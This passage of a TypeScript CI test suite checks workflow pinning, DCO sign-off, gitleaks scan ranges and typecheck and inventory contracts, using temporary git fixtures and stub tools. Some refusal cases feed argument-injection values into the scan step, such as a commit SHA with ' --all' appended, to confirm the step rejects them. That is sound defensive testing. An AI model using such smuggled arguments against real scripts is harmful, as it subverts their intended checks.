    expect(admission).toContain("ref: main\n          fetch-depth: 0\n          persist-credentials: false");
    expect(admission).toContain("package-manager-cache: false");
    expect(admission).toContain("run: node scripts/agent-review-queue.mjs wait");
    expect(admission).not.toContain("run: npm ci --prefer-offline");
    expect(admission.indexOf("run: node scripts/agent-review-queue.mjs probe-toolchain")).toBeLessThan(admission.indexOf("npm ci --ignore-scripts"));
    expect(admission.indexOf("npm ci --ignore-scripts")).toBeLessThan(admission.indexOf("run: node scripts/agent-review-queue.mjs wait"));
  });

  it("cancels and force-cancels orphaned merge-group runs after listing runs before live refs", () => {
    const supersede = readFileSync(join(ROOT, ".github/workflows/merge-queue-supersede.yml"), "utf8");
    const job = workflowJob("cancel-orphaned", supersede);
    expect(job).toContain("actions: write");
    const runsIndex = job.indexOf("actions/workflows/published-tree-ci.yml/runs");
    const refsIndex = job.indexOf("git/matching-refs/heads/gh-readonly-queue/");
    const cancelIndex = job.indexOf("actions/runs/$id/cancel");
    const forceCancelIndex = job.indexOf("actions/runs/$id/force-cancel");
    expect(runsIndex).toBeGreaterThan(-1);
    expect(refsIndex).toBeGreaterThan(runsIndex);
    expect(cancelIndex).toBeGreaterThan(refsIndex);
    expect(forceCancelIndex).toBeGreaterThan(cancelIndex);
  });

  it("holds every pull request to the sign-off the contributing document promises", () => {
    // The promise: CONTRIBUTING.md documents the trailer and says `git commit -s` writes it. Until
    // the `dco` job existed nothing read a commit message, so the requirement was enforced against
    // nobody. These two assertions are what keep the document and the automation the same rule.
    const contributing = readFileSync(join(ROOT, "CONTRIBUTING.md"), "utf8");
    expect(/^Signed-off-by: .+ <.+@.+>$/m.test(contributing)).toBe(true);
    expect(workflow).toContain('npm run check:dco-signoff -- "$RANGE_BASE" "$RANGE_HEAD"');
    expect(workflow).toContain("RANGE_BASE: ${{ github.event.before }}");
    expect(workflow).toContain("fetch-depth: 0");
  });

  it("checks the actual main-push DCO step for root, descendant and refusal ranges", () => {
    const root = mkdtempSync(join(tmpdir(), "public-main-dco-"));
    const environment = gitFixtureEnvironment;
    const git = (...args: string[]) => execFileSync("git", ["-c", "user.name=A Contributor", "-c", "user.email=contributor@example.com", ...args], { cwd: root, env: environment, encoding: "utf8" }).trim();
    const step = workflowJob("dco").split("      - name: Sign-off on every main push\n")[1];
    const command = step?.split("        run: |\n")[1]?.split("\n").map((line) => line.replace(/^ {10}/u, "")).join("\n");
    expect(command).toBeTruthy();
    try {
      writeFileSync(join(root, "dco-signoff-check.ts"), readFileSync(join(ROOT, "scripts/dco-signoff-check.ts")));
      writeFileSync(join(root, "package.json"), JSON.stringify({ type: "module", scripts: { "check:dco-signoff": "node --experimental-strip-types dco-signoff-check.ts" } }));
      git("init", "--quiet", "--initial-branch=main");
      const commit = (signed: boolean) => { git("commit", "--quiet", "--allow-empty", "--no-gpg-sign", ...(signed ? ["-s"] : []), "-m", "public DCO fixture"); return git("rev-parse", "HEAD"); };
      const initial = commit(true), descendant = commit(true);
      commit(false);
      const afterUnsigned = commit(true);
      const run = (base: string, head: string) => spawnSync("bash", ["-e", "-o", "pipefail", "-c", command!], { cwd: root, env: { ...environment, RANGE_BASE: base, RANGE_HEAD: head }, encoding: "utf8", timeout: 20_000 });
      expect(run("0".repeat(40), initial).status).toBe(0);
      expect(run(initial, descendant).status).toBe(0);
      const missing = run(descendant, afterUnsigned);
      expect(missing.status).toBe(1);
      expect(missing.stdout).toContain("without a sign-off: 1");
      expect(run(descendant, descendant).status).toBe(1);
      expect(run("0".repeat(40), descendant).status).toBe(2);
      expect(run("invalid", descendant).status).toBe(2);
    } finally { rmSync(root, { recursive: true, force: true }); }
  });
  it("checks the actual group DCO range and refuses unsigned contributions, unsigned group tips and event drift", () => {
    const root = mkdtempSync(join(tmpdir(), "public-queue-dco-"));
    const environment = gitFixtureEnvironment;
    const git = (...args: string[]) => execFileSync("git", ["-c", "user.name=A Contributor", "-c", "user.email=contributor@example.com", ...args], { cwd: root, env: environment, encoding: "utf8" }).trim();
    const step = workflow.split("      - name: Sign-off on every merge-group commit\n")[1]?.split("      - name: Sign-off on every main push\n")[0];
    const command = step?.split("        run: |\n")[1]?.split("\n").map((line) => line.replace(/^ {10}/u, "")).join("\n");
    expect(command).toBeTruthy();
    expect(step).toContain("RANGE_BASE: ${{ github.event.merge_group.base_sha }}");
    expect(step).toContain("RANGE_HEAD: ${{ github.event.merge_group.head_sha }}");
    try {
      writeFileSync(join(root, "dco-signoff-check.ts"), readFileSync(join(ROOT, "scripts/dco-signoff-check.ts")));
      writeFileSync(join(root, "package.json"), JSON.stringify({ type: "module", scripts: { "check:dco-signoff": "node --experimental-strip-types dco-signoff-check.ts" } }));
      git("init", "--quiet", "--initial-branch=main"); git("add", "."); git("commit", "--quiet", "--no-gpg-sign", "-s", "-m", "baseline");
      const base = git("rev-parse", "HEAD"); let serial = 0;
      const group = (sourceSigned: boolean, mergeSigned: boolean) => {
        serial += 1; const topic = `topic-${serial}`;
        git("checkout", "-qb", topic, base);
        git("commit", "--quiet", "--allow-empty", "--no-gpg-sign", ...(sourceSigned ? ["-s"] : []), "-m", "first contribution");
        git("commit", "--quiet", "--allow-empty", "--no-gpg-sign", "-s", "-m", "signed tip contribution");
        git("checkout", "-qb", `group-${serial}`, base);
        git("merge", "--quiet", "--no-ff", "--no-gpg-sign", ...(mergeSigned ? ["--signoff"] : []), "-m", "Queue group", topic);
        return git("rev-parse", "HEAD");
      };
      const ref = "refs/heads/gh-readonly-queue/main/pr-1-fixture";
      const run = (head: string, patch: Record<string, string> = {}) => spawnSync("bash", ["-e", "-o", "pipefail", "-c", command!], {
        cwd: root, env: { ...environment, QUEUE_ACTION: "checks_requested", RANGE_BASE: base, RANGE_HEAD: head,
          RANGE_BASE_REF: "refs/heads/main", RANGE_REF: ref, GITHUB_REF: ref, GITHUB_SHA: head, ...patch }, encoding: "utf8", timeout: 20_000,
      });
      const signed = group(true, true); const pass = run(signed);
      expect(pass.status).toBe(0); expect(pass.stdout).toContain("- commits read: 3");
      for (const patch of [{ QUEUE_ACTION: "destroyed" }, { RANGE_BASE: "" }, { RANGE_BASE: "invalid" }, { RANGE_BASE: "0".repeat(40) },
        { RANGE_BASE: signed }, { RANGE_HEAD: "f".repeat(40) }, { RANGE_BASE_REF: "refs/heads/other" },
        { RANGE_REF: "refs/heads/main" }, { GITHUB_REF: "refs/heads/gh-readonly-queue/main/pr-2-fixture" }, { GITHUB_SHA: base }])
        expect(run(signed, patch).status).not.toBe(0);
      const unsignedContribution = run(group(false, true));
      expect(unsignedContribution.status).toBe(1); expect(unsignedContribution.stdout).toContain("without a sign-off: 1");
      const unsignedGroup = run(group(true, false));
      expect(unsignedGroup.status).toBe(1); expect(unsignedGroup.stdout).toContain("without a sign-off: 1");
      expect(run(signed).status).not.toBe(0); // Event head no longer matches the actual checkout.
    } finally { rmSync(root, { recursive: true, force: true }); }
  });

  it("pins CI and release runtimes while relaying the exact pack runtime to publication", () => {
    for (const name of ["published-tree-ci", "publish-package", "publish-packages", "publish-source-preview", "registry-tutorial"]) {
      const source = readFileSync(join(ROOT, `.github/workflows/${name}.yml`), "utf8");
      const setups = source.split(/^ {6}- uses: actions\/setup-node@/mu).slice(1);
      expect(setups.length, name).toBeGreaterThan(0);
      for (const setup of setups) {
        const step = setup.split(/^ {6}- /mu)[0]!;
        const relayed = name === "publish-packages" && step.includes("node-version: ${{ needs.pack.outputs.node-version }}");
        expect(step).toContain(relayed ? "node-version: ${{ needs.pack.outputs.node-version }}" : "node-version: 24.24.0");
        expect(step).not.toContain("node-version-file:");
      }
    }
    const packages = readFileSync(join(ROOT, ".github/workflows/publish-packages.yml"), "utf8");
    expect(packages).toContain("node-version: ${{ steps.node.outputs.version }}");
    expect(workflowJob("pack", packages)).toContain('echo "version=$(node -p \'process.versions.node\')" >> "$GITHUB_OUTPUT"');
    expect(workflowJob("publish", packages)).toContain("node-version: ${{ needs.pack.outputs.node-version }}");
    const tutorial = readFileSync(join(ROOT, ".github/workflows/registry-tutorial.yml"), "utf8");
    expect(workflowJob("registry-tutorial", tutorial)).toContain("node-version: 24.24.0");
    expect(packages).not.toContain("registry-tutorial");
    expect(REQUIRED_CONTEXTS).not.toContain("registry-tutorial");
    expect(REQUIRED_CONTEXTS).not.toContain("Guide tutorial against the npm registry");
    expect(REQUIRED_CONTEXTS).not.toContain("Guide tutorial against the npm registry (advisory)");
  });

  it("pins every action and verifies the runtime and scanner before use", () => {
    const uses = [...workflow.matchAll(/uses: [^@\n]+@([^\s#]+)(?:\s+#\s+v\d+)?/g)].map((match) => match[1]);
    expect(uses.length).toBeGreaterThan(0);
    expect(uses.every((sha) => /^[a-f0-9]{40}$/u.test(sha))).toBe(true);
    expect(readFileSync(join(ROOT, ".nvmrc"), "utf8").trim()).toBe("24.24.0");
    for (const name of ["typecheck", "install-pack", "install-packages", "install-starter", "install-browser", "install-fixture", "install-fresh-store", "lookup-matrix", "test-prep", "test-full-shard", "pgtap", "managed-services-leg", "blob-s3"]) {
      const job = workflowJob(name);
      expect(job).toContain('test "$(node -p \'process.versions.node.split(".")[0]\')" = "24"');
      expect(job).toContain('test "$(npm --version)" = "11.21.3"');
      expect(job).toContain('test "$(node -p \'require("./package.json").engines.node\')" = "24.x"');
      expect(job).toContain('test "$(node -p \'require("./package.json").packageManager\')" = "npm@11.21.3"');
      expect(job).toContain("node-version: 24.24.0");
    }
    expect(workflow).toContain("gitleaks_8.30.1_linux_x64.tar.gz");
    expect(workflow).toContain("551f6fc83ea457d62a0d98237cbad105af8d557003051f41f3e7ca7b3f2470eb");
    expect(workflow).toContain("ripgrep-16.0.0-x86_64-unknown-linux-musl.tar.gz");
    expect(workflow).toContain("54268ab4643c00a290a29b0086066d64b3f56236dd805ec64629a86f9bd29fd0");
    expect(workflow).toContain("gitleaks git . --config config/gitleaks.toml --redact --no-banner");
  });

  it("scans non-empty pull-request and merge-group ranges, full history on scanner input changes, and only the event commit's history on push", () => {
    const job = workflowJob("gitleaks");
    expect(job).toContain("fetch-depth: 0");
    const step = job.split("      - name: Scan the event range, or the complete available history\n")[1] ?? "";
    for (const binding of ["PR_BASE: ${{ github.event.pull_request.base.sha }}", "PR_HEAD: ${{ github.event.pull_request.head.sha }}",
      "GROUP_BASE: ${{ github.event.merge_group.base_sha }}", "GROUP_HEAD: ${{ github.event.merge_group.head_sha }}"]) expect(step).toContain(binding);
    const command = step.split("        run: |\n")[1]?.split("\n").map((line) => line.replace(/^ {10}/u, "")).join("\n");
    expect(command).toBeTruthy();
    expect(command).not.toContain("${{");
    const root = mkdtempSync(join(tmpdir(), "public-gitleaks-range-"));
    const repo = join(root, "repo"), bin = join(root, "bin"), calls = join(root, "calls");
    const environment = gitFixtureEnvironment;
    const git = (...args: string[]) => execFileSync("git", ["-c", "user.name=A Contributor", "-c", "user.email=contributor@example.com", ...args], { cwd: repo, env: environment, encoding: "utf8" }).trim();
    try {
      mkdirSync(repo); mkdirSync(bin);
      // A recording stand-in for the scanner: the step's argv is the contract under test.
      writeFileSync(join(bin, "gitleaks"), "#!/bin/sh\nprintf '[%s]' \"$@\" >> \"$SCAN_CALLS\"\necho >> \"$SCAN_CALLS\"\n");
      chmodSync(join(bin, "gitleaks"), 0o755);
      git("init", "--quiet", "--initial-branch=main");
      git("commit", "--quiet", "--allow-empty", "--no-gpg-sign", "-m", "base");
      const base = git("rev-parse", "HEAD");
      git("commit", "--quiet", "--allow-empty", "--no-gpg-sign", "-m", "head");
      const head = git("rev-parse", "HEAD"), tree = git("rev-parse", "HEAD^{tree}");
      // Each later commit changes one scanner input, so a range that includes it re-checks history.
      mkdirSync(join(repo, "config"));
      writeFileSync(join(repo, "config/gitleaks.toml"), "[extend]\nuseDefault = true\n");
      git("add", "config/gitleaks.toml"); git("commit", "--quiet", "--no-gpg-sign", "-m", "scanner rules");
      const rules = git("rev-parse", "HEAD");
      writeFileSync(join(repo, ".gitleaksignore"), "fingerprint\n");
      git("add", ".gitleaksignore"); git("commit", "--quiet", "--no-gpg-sign", "-m", "scanner ignore list");
      const ignored = git("rev-parse", "HEAD");
      git("rm", "--quiet", ".gitleaksignore"); git("commit", "--quiet", "--no-gpg-sign", "-m", "remove the ignore list");
      const unignored = git("rev-parse", "HEAD");
      const run =(event: string, patch: Record<string, string> = {}) => {
        writeFileSync(calls, "");
        const result = spawnSync("bash", ["-e", "-o", "pipefail", "-c", command!], { cwd: repo, encoding: "utf8", timeout: 20_000,
          env: { ...environment, PATH: `${bin}:${environment.PATH ?? ""}`, SCAN_CALLS: calls, GITHUB_EVENT_NAME: event, GITHUB_SHA: "", PR_BASE: "", PR_HEAD: "", GROUP_BASE: "", GROUP_HEAD: "", ...patch } });
        return { status: result.status, calls: readFileSync(calls, "utf8") };
      };
      const scanArgs = "[git][.][--config][config/gitleaks.toml][--redact][--no-banner]";
      const full = `${scanArgs}\n`;
      const range = `${scanArgs}[--log-opts][${base}..${head}]\n`;
      const all = { PR_BASE: base, PR_HEAD: head, GROUP_BASE: base, GROUP_HEAD: head };
      expect(run("pull_request", { PR_BASE: base, PR_HEAD: head })).toEqual({ status: 0, calls: range });
      expect(run("merge_group", { GROUP_BASE: base, GROUP_HEAD: head })).toEqual({ status: 0, calls: range });
      // The event SHA differs from the checkout's HEAD. Require the exact argv, which excludes --all.
      for (const event of ["push", "workflow_dispatch", ""]) {
        expect(run(event, { ...all, GITHUB_SHA: head })).toEqual({ status: 0, calls: `${scanArgs}[--log-opts=${head}]\n` });
      }
      expect(run("pull_request", { PR_BASE: head, PR_HEAD: rules })).toEqual({ status: 0, calls: full });
      expect(run("pull_request", { PR_BASE: base, PR_HEAD: ignored })).toEqual({ status: 0, calls: full });
      expect(run("merge_group", { GROUP_BASE: rules, GROUP_HEAD: ignored })).toEqual({ status: 0, calls: full });
      expect(run("merge_group", { GROUP_BASE: ignored, GROUP_HEAD: unignored })).toEqual({ status: 0, calls: full });
      const absent = "1".repeat(40);
      const refusals: [string, Record<string, string>][] = [
        ["push", all], ["push", { GITHUB_SHA: head.slice(0, 39) }], ["push", { GITHUB_SHA: `${head} --all` }],
        ["push", { GITHUB_SHA: absent }], ["push", { GITHUB_SHA: tree }],
        ["pull_request", {}], ["pull_request", { PR_BASE: base }], ["pull_request", { GROUP_BASE: base, GROUP_HEAD: head }],
        ["pull_request", { PR_BASE: "A".repeat(40), PR_HEAD: head }], ["pull_request", { PR_BASE: base.slice(0, 39), PR_HEAD: head }],
        ["pull_request", { PR_BASE: "--all", PR_HEAD: head }], ["pull_request", { PR_BASE: `${base} --all`, PR_HEAD: head }],
        ["pull_request", { PR_BASE: absent, PR_HEAD: head }], ["pull_request", { PR_BASE: base, PR_HEAD: tree }],
        ["merge_group", { PR_BASE: base, PR_HEAD: head }], ["merge_group", { GROUP_BASE: base, GROUP_HEAD: `${head}\n` }],
        ["merge_group", { GROUP_BASE: base, GROUP_HEAD: absent }],
        ["pull_request", { PR_BASE: head, PR_HEAD: head }], ["merge_group", { GROUP_BASE: head, GROUP_HEAD: head }],
        ["pull_request", { PR_BASE: head, PR_HEAD: base }], ["merge_group", { GROUP_BASE: head, GROUP_HEAD: base }],
      ];
      for (const [event, patch] of refusals) expect(run(event, patch)).toEqual({ status: 1, calls: "" });
    } finally { rmSync(root, { recursive: true, force: true }); }
  });

  it("runs the closed public root build instead of source-only prebuild machinery", () => {
    expect(workflow).toContain("npm run build");
    expect(workflow).not.toContain("--workspaces --if-present");
    expect(workflow).not.toContain("guard-hidden-sandbox-preview-env");
    expect(workflow).not.toContain("oss-split-install-proof");
  });

  it("scopes the test run to directories that still exist", () => {
    const scope = [...PUBLIC_TEST_SCOPE];
    expect(workflow).toContain("run: node scripts/ci-vitest-shard.mjs");
    expect(workflow.match(/run: node scripts\/ci-vitest-shard\.mjs[^\n]*/gu)).toEqual([
      "run: node scripts/ci-vitest-shard.mjs --total 10 --plan-out .context/scratch/ci-vitest-shard-plan.json",
      "run: node scripts/ci-vitest-shard.mjs --shard ${{ matrix.shard }} --total 10 --plan .context/scratch/ci-vitest-shard-plan.json --skip-pretest",
    ]);
    expect(PUBLIC_TEST_COMMAND).toBe("node scripts/run-vitest.mjs run");
    expect(scope).toEqual(["api", "mcp", "scripts", "server", "src", "tests"]);
    const tracked = execFileSync("git", ["ls-files", "-z", ...scope], { cwd: ROOT, encoding: "utf8", maxBuffer: 16 * 1024 * 1024 }).split("\0").filter(Boolean);
    for (const target of scope) expect(tracked.some((path) => path === target || path.startsWith(`${target}/`))).toBe(true);
  });
});

describe("the public-only inventory check", () => {
  it("binds a public checkout without reading the private source catalogue", () => {
    const root = mkdtempSync(join(tmpdir(), "published-inventory-"));
    const digest = (contents: string) => `sha256-${createHash("sha256").update(contents).digest("hex")}`;
    try {
      const policy = `${JSON.stringify({ schemaVersion: 1, activePaths: ["README.md"], contracts: [{ id: "entrypoint", owners: ["README.md"] }] }, null, 2)}\n`;
      const baselinePath = "db/platform/migrations/00000000000000_platform_baseline.sql", baseline = "CREATE TABLE example(id integer);\n";
      const paths = [...new Set([baselinePath, "README.md", "config/openlup-policy-registry.json", "config/openlup-publication-catalog.json", "config/openlup-source-release-contract.json", "config/platform-migration-manifest.json", "src/integrations/supabase/types.ts", "package-lock.json", "packages/core/package-lock.json", ...packageManifestPaths, ...PUBLIC_EXECUTION_ENTRYPOINTS])].sort();
      const catalogue = createPublicPublicationCatalog(paths.filter((path) => !isManifestPinnedSqlArea(path)).map((path) => ({ path, class: "public-output" })), []).contents;
      const manifest = publicRootManifest();
      const lock = "{}\n";
      const migration = JSON.stringify({ schemaVersion: 1, baseline: { file: baselinePath, sha256: digest(baseline).slice(7) }, forward: [], objectInventorySha256: digest("objects").slice(7) }); const types = "export type Database = Record<string, any>;\n";
      const contract = createSourceReleaseContract({ inventoryDigest: publicPublicationCatalogDigests(catalogue).inventoryDigest, classDigest: digest(JSON.stringify(paths)), packageDigest: digest(manifest), rootLockDigest: digest(lock), coreLockDigest: digest(lock), migrationManifestDigest: digest(migration), databaseTypesDigest: digest(types), policyRegistryDigest: digest(policy), publicationCatalogDigest: digest(catalogue) }).contents;
      const files = new Map([["README.md", "# Public\n"], ["package-lock.json", lock], ["packages/core/package-lock.json", lock], ["config/platform-migration-manifest.json", migration], ["src/integrations/supabase/types.ts", types], ["config/openlup-policy-registry.json", policy], ["config/openlup-publication-catalog.json", catalogue], ["config/openlup-source-release-contract.json", contract]]);
      for (const [path, contents] of files) { mkdirSync(dirname(join(root, path)), { recursive: true }); writeFileSync(join(root, path), contents); }
      mkdirSync(dirname(join(root, baselinePath)), { recursive: true }); writeFileSync(join(root, baselinePath), baseline);
      for (const path of PUBLIC_EXECUTION_ENTRYPOINTS) { mkdirSync(dirname(join(root, path)), { recursive: true }); writeFileSync(join(root, path), "public\n"); }
      writePackageManifests(root);
      execFileSync("git", ["init", "-q"], { cwd: root });
      execFileSync("git", ["add", "."], { cwd: root });
      const lines: string[] = [];
      expect(publicInventoryVerdict(root, (line) => lines.push(line))).toBe(true);
      expect(lines.join("\n")).toContain(`tracked public paths: ${paths.length}`);
      writeFileSync(join(root, baselinePath), `${baseline}SELECT 1;\n`);
      expect(() => publicInventoryVerdict(root, () => undefined)).toThrow("SHA-256 mismatch");
      writeFileSync(join(root, baselinePath), baseline);
      const manifestWithSeam = JSON.parse(manifest) as Record<string, unknown>;
      manifestWithSeam.imports = { "#seam": { default: "./src/a.ts" } };
      writeFileSync(join(root, "package.json"), JSON.stringify(manifestWithSeam));
      const seamLines: string[] = [];
      expect(publicInventoryVerdict(root, (line) => seamLines.push(line))).toBe(false);
      expect(seamLines.join("\n")).toContain("unresolved conditional seam");
      writeFileSync(join(root, "package.json"), `${manifest}\n`);
      const stale: string[] = [];
      expect(publicInventoryVerdict(root, (line) => stale.push(line))).toBe(true);
      expect(stale.join("\n")).toContain("committed snapshot stale (refreshed at release prep)");
      writeFileSync(join(root, "package-lock.json"), "broken input is still hashed\n");
      writeFileSync(join(root, "config/openlup-publication-catalog.json"), "broken JSON");
      expect(() => publicInventoryVerdict(root, () => undefined)).toThrow();
    } finally {
      rmSync(root, { recursive: true, force: true });
    }
  });

  it("refuses a contract that still carries the retired downstream sourceSeed field", () => {
    const zero = `sha256-${"0".repeat(64)}`;
    const contract = JSON.parse(createSourceReleaseContract({ inventoryDigest: zero, classDigest: zero, packageDigest: zero, rootLockDigest: zero, coreLockDigest: zero, migrationManifestDigest: zero, databaseTypesDigest: zero, policyRegistryDigest: zero, publicationCatalogDigest: zero }).contents) as Record<string, unknown>;
    expect(() => validateSourceReleaseContract(JSON.stringify(contract))).not.toThrow();
    for (const sourceSeed of [{ publicationCatalogInventoryDigest: zero, publicationCatalogClassDigest: zero }, {}, null]) {
      expect(() => validateSourceReleaseContract(JSON.stringify({ ...contract, sourceSeed }))).toThrow(/sourceSeed is a retired downstream field/);
    }
  });
});

describe("the public-only typecheck contract", () => {
  const zeroDebt = {
    typecheck: {
      projects: ["tsconfig.public.json"],
      signedPreviewDebt: {
        unresolvedEdges: { mode: "exact-ratchet" as const, pairs: 0, importers: 0, targets: 0, digest: "sha256-e3b0c44298fc1c149afbf4c8996fb924", pairHashes: [] },
        inferenceCascades: { mode: "ceiling-ratchet" as const, diagnostics: 0 },
      },
    },
  };
  const releaseContract = (compatibility: typeof zeroDebt | null = zeroDebt) => {
    const value = `sha256-${"0".repeat(64)}`;
    return createSourceReleaseContract({ inventoryDigest: value, classDigest: value, packageDigest: value,
      rootLockDigest: value, coreLockDigest: value, migrationManifestDigest: value, databaseTypesDigest: value,
      policyRegistryDigest: value, publicationCatalogDigest: value, ...(compatibility === null ? {} : { compatibility }) }).contents;
  };

  it("compiles solely from the release contract when the private measurement baseline is absent", async () => {
    const root = mkdtempSync(join(tmpdir(), "published-typecheck-"));
    try {
      symlinkSync(join(ROOT, "node_modules"), join(root, "node_modules"), "dir");
      writeFileSync(join(root, "index.ts"), "export const publicValue: string = 'ok';\n");
      writeFileSync(join(root, "tsconfig.public.json"), JSON.stringify({ compilerOptions: { strict: true }, files: ["index.ts"] }));
      const lines: string[] = [];
      expect(await typecheckVerdict(root, releaseContract(), (line) => lines.push(line))).toBe(true);
      expect(lines.join("\n")).toContain("projects: tsconfig.public.json");
    } finally {
      rmSync(root, { recursive: true, force: true });
    }
  });

  it("refuses a missing or malformed public compatibility contract before compiling", async () => {
    await expect(typecheckVerdict(ROOT, releaseContract(null), () => undefined)).rejects.toThrow(/missing public typecheck/);
    const malformed = JSON.parse(releaseContract()) as { compatibility: typeof zeroDebt };
    malformed.compatibility.typecheck.signedPreviewDebt.unresolvedEdges.digest = "sha256-not-signed";
    await expect(typecheckVerdict(ROOT, JSON.stringify(malformed), () => undefined)).rejects.toThrow(/malformed signed preview/);
  });

  it("refuses a zero-debt verdict when the compiler is absent", async () => {
    const root = mkdtempSync(join(tmpdir(), "published-typecheck-no-compiler-"));
    try {
      writeFileSync(join(root, "tsconfig.public.json"), "{}\n");
      await expect(typecheckVerdict(root, releaseContract(), () => undefined)).rejects.toThrow(/compiler did not run/);
    } finally { rmSync(root, { recursive: true, force: true }); }
  });

  it("runs projects concurrently up to the cap and assembles diagnostics in input order", async () => {
    const root = mkdtempSync(join(tmpdir(), "published-typecheck-parallel-"));
    try {
      const cap = Math.min(4, Math.max(1, availableParallelism()));
      const tscDir = join(root, "node_modules", "typescript", "bin");
      mkdirSync(tscDir, { recursive: true });
      const stateDir = join(root, ".fake-tsc-state");
      mkdirSync(stateDir, { recursive: true });
      writeFileSync(join(tscDir, "tsc"), `
const { existsSync, readdirSync, rmSync, writeFileSync } = require("node:fs");
const { join } = require("node:path");
const project = process.argv[process.argv.indexOf("-p") + 1];
const stateDir = ${JSON.stringify(stateDir)};
const activePath = join(stateDir, project + ".active");
writeFileSync(activePath, "1");
writeFileSync(join(stateDir, project + ".started"), "1");
const activeCount = readdirSync(stateDir).filter((name) => name.endsWith(".active")).length;
writeFileSync(join(stateDir, project + ".observed"), String(activeCount));
const sleep = (ms) => new Promise((resolve) => setTimeout(resolve, ms));
(async () => {
  if (project === "p0.json" && ${cap > 1 ? "true" : "false"}) {
    const deadline = Date.now() + 3000;
    while (Date.now() < deadline && !existsSync(join(stateDir, "p1.json.started"))) {
      await sleep(15);
    }
    if (existsSync(join(stateDir, "p1.json.started"))) {
      writeFileSync(join(stateDir, "saw-parallel"), "1");
    }
    await sleep(60);
  } else {
    await sleep(40);
  }
  const index = project.slice(1, -5);
  console.log("a" + index + ".ts(1,1): error TS2307: Cannot find module './missing" + index + "'");
  console.error("error TS5023: Unknown compiler option '--bogus" + index + "'.");
  rmSync(activePath, { force: true });
  process.exit(2);
})();
`);
      const projects = ["p0.json", "p1.json", "p2.json", "p3.json", "p4.json"];
      const result = await runPublicTypecheckProjects(root, projects);
      expect(result.positioned.map((d) => d.file)).toEqual(["a0.ts", "a1.ts", "a2.ts", "a3.ts", "a4.ts"]);
      expect(result.unpositioned).toEqual(projects.map((p, index) => `${p}: error TS5023: Unknown compiler option '--bogus${index}'.`));
      const observed = projects.map((p) => Number(readFileSync(join(stateDir, `${p}.observed`), "utf8")));
      expect(Math.max(...observed)).toBeLessThanOrEqual(cap);
      if (cap > 1) {
        expect(existsSync(join(stateDir, "saw-parallel"))).toBe(true);
      }
    } finally {
      rmSync(root, { recursive: true, force: true });
    }
  });

  it("propagates non-zero compiler exit errors when no diagnostics are emitted", async () => {
    const root = mkdtempSync(join(tmpdir(), "published-typecheck-error-"));
    try {
      const tscDir = join(root, "node_modules", "typescript", "bin");
      mkdirSync(tscDir, { recursive: true });
      writeFileSync(join(tscDir, "tsc"), `
const project = process.argv[process.argv.indexOf("-p") + 1];
if (project === "bad.json") process.exit(2);
process.exit(0);
`);
      await expect(runPublicTypecheckProjects(root, ["good.json", "bad.json"])).rejects.toThrow("bad.json: the compiler did not run successfully (exit 2)");
    } finally {
      rmSync(root, { recursive: true, force: true });
    }
  });

  it("enables --incremental tsbuildinfo cache locally or when opted in via OPENLUP_TYPECHECK_CI_CACHE=1 in git checkouts", async () => {
    const root = mkdtempSync(join(tmpdir(), "published-typecheck-inc-"));
    try {
      const tscDir = join(root, "node_modules", "typescript", "bin");
      const compiler = join(tscDir, "tsc");
      const argvLog = join(root, "argv.json");
      mkdirSync(tscDir, { recursive: true });
      writeFileSync(compiler, `
const fs = require("node:fs");
fs.writeFileSync(${JSON.stringify(argvLog)}, JSON.stringify(process.argv.slice(2)));
process.exit(0);
`);

      // Without .git, incremental is disabled.
      expect(resolvePublicTypecheckArgs(root, compiler, "tsconfig.app.json", {})).toEqual({
        args: [compiler, "-p", "tsconfig.app.json", "--noEmit", "--pretty", "false"],
      });

      // With .git, bare CI=true and OPENLUP_PREFLIGHT_NO_CACHE=1 disable incremental;
      // OPENLUP_TYPECHECK_CI_CACHE=1 opts CI in unless OPENLUP_PREFLIGHT_NO_CACHE=1 is set.
      mkdirSync(join(root, ".git"), { recursive: true });
      expect(resolvePublicTypecheckArgs(root, compiler, "tsconfig.app.json", { CI: "true" }).args).not.toContain("--incremental");
      expect(resolvePublicTypecheckArgs(root, compiler, "tsconfig.app.json", { OPENLUP_PREFLIGHT_NO_CACHE: "1" }).args).not.toContain("--incremental");
      expect(resolvePublicTypecheckArgs(root, compiler, "tsconfig.app.json", {
        CI: "true",
        OPENLUP_TYPECHECK_CI_CACHE: "1",
      }).args).toContain("--incremental");
      expect(resolvePublicTypecheckArgs(root, compiler, "tsconfig.app.json", {
        CI: "true",
        OPENLUP_TYPECHECK_CI_CACHE: "1",
        OPENLUP_PREFLIGHT_NO_CACHE: "1",
      }).args).not.toContain("--incremental");

      // Local git checkout enables incremental into .context/scratch/tsc/.
      const expectedFile = join(root, ".context", "scratch", "tsc", "tsconfig.app.json.tsbuildinfo");
      await runPublicTypecheckProjects(root, ["tsconfig.app.json"], {});
      expect(existsSync(join(root, ".context", "scratch", "tsc"))).toBe(true);
      expect(JSON.parse(readFileSync(argvLog, "utf8"))).toEqual([
        "-p", "tsconfig.app.json", "--noEmit", "--pretty", "false",
        "--incremental", "--tsBuildInfoFile", expectedFile,
      ]);

      // Bypass under CI=true forwards no incremental flags.
      await runPublicTypecheckProjects(root, ["tsconfig.app.json"], { CI: "true" });
      expect(JSON.parse(readFileSync(argvLog, "utf8"))).toEqual([
        "-p", "tsconfig.app.json", "--noEmit", "--pretty", "false",
      ]);
    } finally {
      rmSync(root, { recursive: true, force: true });
    }
  });
});

describe("the materialized output inventory", () => {
  it("reads filesystem writes and refuses added, deleted and swapped output paths", () => {
    const root = mkdtempSync(join(tmpdir(), "materialized-output-"));
    try {
      mkdirSync(join(root, "nested"));
      writeFileSync(join(root, "README.md"), "public\n");
      writeFileSync(join(root, "nested", "owned.txt"), "public\n");
      const expected = ["README.md", "nested/owned.txt"];
      expect(materializedOutputPaths(root)).toEqual(expected);
      expect(assertMaterializedOutputInventory(root, expected)).toEqual(expected);
      writeFileSync(join(root, "added.txt"), "unexpected\n");
      expect(() => assertMaterializedOutputInventory(root, expected)).toThrow(/extra added\.txt/);
      rmSync(join(root, "added.txt"));
      rmSync(join(root, "README.md"));
      expect(() => assertMaterializedOutputInventory(root, expected)).toThrow(/missing README\.md/);
      writeFileSync(join(root, "replacement.md"), "wrong output\n");
      expect(() => assertMaterializedOutputInventory(root, expected)).toThrow(/missing README\.md; extra replacement\.md/);
    } finally {
      rmSync(root, { recursive: true, force: true });
    }
  });
});

describe("the materialized public catalogue", () => {
  it("matches the publication catalogue to the tracked checkout", () => {
    const catalogue = readFileSync(join(ROOT, PUBLICATION_CATALOG_PATH), "utf8");
    const paths = liveSourceInventory(ROOT).map(({ path }) => path);
    expect(() => assertMaterializedPublicationCatalog(ROOT, catalogue, paths)).not.toThrow();
